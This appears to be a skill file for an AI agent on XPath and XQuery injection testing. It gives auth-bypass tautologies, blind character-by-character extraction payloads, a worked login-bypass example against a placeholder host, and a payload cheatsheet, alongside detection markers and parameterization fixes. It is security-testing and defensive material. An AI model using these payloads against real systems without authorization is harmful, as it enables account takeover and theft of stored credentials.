---
name: offensive-xpath-injection
description: XPath and XQuery injection testing against applications that query XML documents or XML databases for authentication, lookup, or configuration. Covers XPath filter metacharacter injection, authentication bypass via always-true predicates, boolean- and error-based blind extraction of arbitrary nodes with string-length and substring, and blind XPath injection that reconstructs the whole document without knowing its schema. Use this when a login or search is backed by an XML file or native XML database (BaseX, eXist, MarkLogic), when input lands in an XPath/XQuery expression, or when SQLi-style quotes change behavior but the back end is XML. Trigger terms: XPath injection, XQuery injection, XML query injection, blind XPath, XML auth bypass.
---

# Offensive XPath Injection

XPath injection is the XML analogue of SQL injection: user input is concatenated into an XPath expression that selects nodes from an XML document, and unescaped quotes/metacharacters let you rewrite the node selection. Because XPath has **no access control and a uniform query surface over the entire document**, a single injectable field often reads any node — there are no table privileges to stop you. Targets are apps that store users or config in XML and authenticate or search with expressions like `//user[name/text()='INPUT' and pass/text()='INPUT']`. Native XML databases add XQuery, which broadens the same class.

## Quick Workflow

1. **Locate XPath sinks** — XML-backed login, lookup, or filter. Tells: `.xml` data stores, XQuery endpoints, SOAP/XML services selecting nodes.
2. **Confirm** with a single quote and a tautology; watch for XPath errors or auth/filter changes.
3. **Bypass authentication** with an always-true predicate.
4. **Blind-extract** the document with `string-length()` + `substring()` boolean oracles.
5. **Walk the tree** with positional predicates (`[position()=N]`, `name()`, `count()`), no schema required.
6. **Capture the injected predicate**; escaping/parameterization is the fix and the detection key.

## Confirming and Bypassing

Classic string break and tautology inside the predicate:

```
Username: ' or '1'='1
Password: ' or '1'='1
→ //user[name/text()='' or '1'='1' and pass/text()='' or '1'='1']
```

Robust always-true variants that survive different quoting and precedence:

```
' or 1=1 or ''='
'] | //user[name='admin
' or count(/*)=count(/*) or '
x' or name()='username' or 'x'='y
```

A quote that produces an XPath/XQuery error (`unterminated string`, `Invalid expression`, parser exception) confirms injection even without a visible bypass.

## Blind Extraction (schema-free)

XPath has no comments and no `UNION`, so blind extraction leans on string functions as boolean oracles. You never need to know the element names — `name()`, `count()`, and positional predicates enumerate the tree for you.

```
// How many child nodes under root?
' or count(/*)=1 or 'a'='b           // flip N until true

// Name length of the first element
' or string-length(name(/*[1]))=4 or 'a'='b

// Character-by-character on a value
' or substring((//user[position()=1]/password),1,1)='a' or 'a'='b

// Existence / content probes
' or //user[position()=1]/password != '' or 'a'='b
```

Each clause returns a present/absent or true/false signal; script the walk over `count`, `name`, `string-length`, and `substring`.

## Error-Based and XQuery Notes

Some engines leak node content in error messages when you force a type or structural fault — capture those directly. For native XML databases, XQuery lets you move from selection to richer expressions (FLWOR, `doc()`), so test whether the endpoint evaluates XQuery and whether `doc()`/`collection()` can reach other documents (treat any file/URL reach as high severity and flag for review).

## Framework-Specific Sinks

Look for an XPath expression built from input over an XML store:

- **PHP:** `$xml->xpath("//user[name='$u' and pass='$p']")` (SimpleXML) or `DOMXPath::query("//user[name='$u']")`.
- **Java:** `XPathFactory.newInstance().newXPath().evaluate("//user[name='" + u + "']", doc)`.
- **.NET:** `nav.Select("//user[name='" + u + "']")` (`XPathNavigator`) or `doc.SelectNodes(...)`.
- **Python:** `tree.xpath("//user[name='%s']" % u)` (`lxml`) — concatenation; parameterize with `tree.xpath("//user[name=$u]", u=u)`.
- **Native XML DBs (BaseX, eXist-db, MarkLogic):** XQuery endpoints where the predicate or a FLWOR `where` clause is built from input; also test whether `doc()`/`collection()` are reachable.

Tells: a `.xml` user/config store, SOAP/XML services selecting nodes, or a stack with no SQL database but quote-sensitive auth.

## Worked Example

Target: a PHP SimpleXML login over `users.xml`, filter `//user[name='INPUT' and password='INPUT']`.

Baseline:

```http
POST /login.php HTTP/1.1
Host: target.example
Content-Type: application/x-www-form-urlencoded

username=admin&password=wrong
```
```http
HTTP/1.1 200 OK

<p>Invalid username or password.</p>
```

Inject a tautology into both fields:

```http
POST /login.php HTTP/1.1
Host: target.example
Content-Type: application/x-www-form-urlencoded

username=admin&password=' or '1'='1
```

The filter becomes `//user[name='admin' and password='' or '1'='1']`; the trailing `or '1'='1'` makes the predicate always true, so the first `user` node is selected:

```http
HTTP/1.1 302 Found
Location: /home
Set-Cookie: PHPSESSID=...; HttpOnly

```

Blind follow-up to read the admin password node without a schema, using the response as a boolean oracle (login page vs redirect):

```
password=' or substring((//user[1]/password),1,1)='a' or 'a'='b
```

A 302 means character 1 is `a`; iterate position and character. Record the tautology, the redirect, and one oracle request as evidence.

## Detection / Defender View

XPath metacharacters in auth/search parameters are a clean request-side signal; the function vocabulary is distinctive.

**Request-side markers (attack-payload signal):**
- Quote-breaking tautologies in login/search params: `' or '1'='1`, `' or 1=1 or ''='`, `'] | //`, `x' or name()=`.
- XPath function tokens where user data belongs: `substring(`, `string-length(`, `count(`, `position()`, `name(`, `/text()`, `//user[`, `//*[`.
- XQuery reach primitives: `doc(`, `collection(` in input.

**Response-side markers (review-tier, effects only):**
- XPath/XQuery error strings: `XPathException`, `Invalid expression`, `unterminated string literal`, `SaxonApiException`, `net.sf.saxon`, `org.apache.xpath`, `XPST`/`XPTY` error codes.
- A login/lookup returning a session or full node set for a quote-tautology input — bypass-shaped, for human review.

**Defender fix:** parameterize with precompiled XPath variables (`XPathExpression` + variable bindings), escape quotes/metacharacters, validate input type, and avoid building expressions by string concatenation.

## Engagement Cheatsheet

| Goal | Payload | Notes |
|---|---|---|
| Confirm | `'` → error | Unterminated string |
| Auth bypass | `' or '1'='1` | Both fields |
| Robust true | `' or 1=1 or ''='` | Precedence-safe |
| Node merge | `'] \| //user[name='admin` | Union select |
| Count children | `' or count(/*)=N or 'a'='b` | Enumerate tree |
| Name length | `' or string-length(name(/*[1]))=N or 'a'='b` | No schema needed |
| Char read | `' or substring((//user[1]/password),K,1)='c' or 'a'='b` | Walk value |

## Key References

- OWASP WSTG — Testing for XPath Injection; OWASP XML Security / Injection Cheat Sheets.
- Amit Klein, "Blind XPath Injection" (original research).
- W3C XPath 1.0/2.0 and XQuery specifications.
- CWE-643: Improper Neutralization of Data within XPath Expressions.

---
*Contributed by [Nullifidian](https://github.com/Nullifidian).*
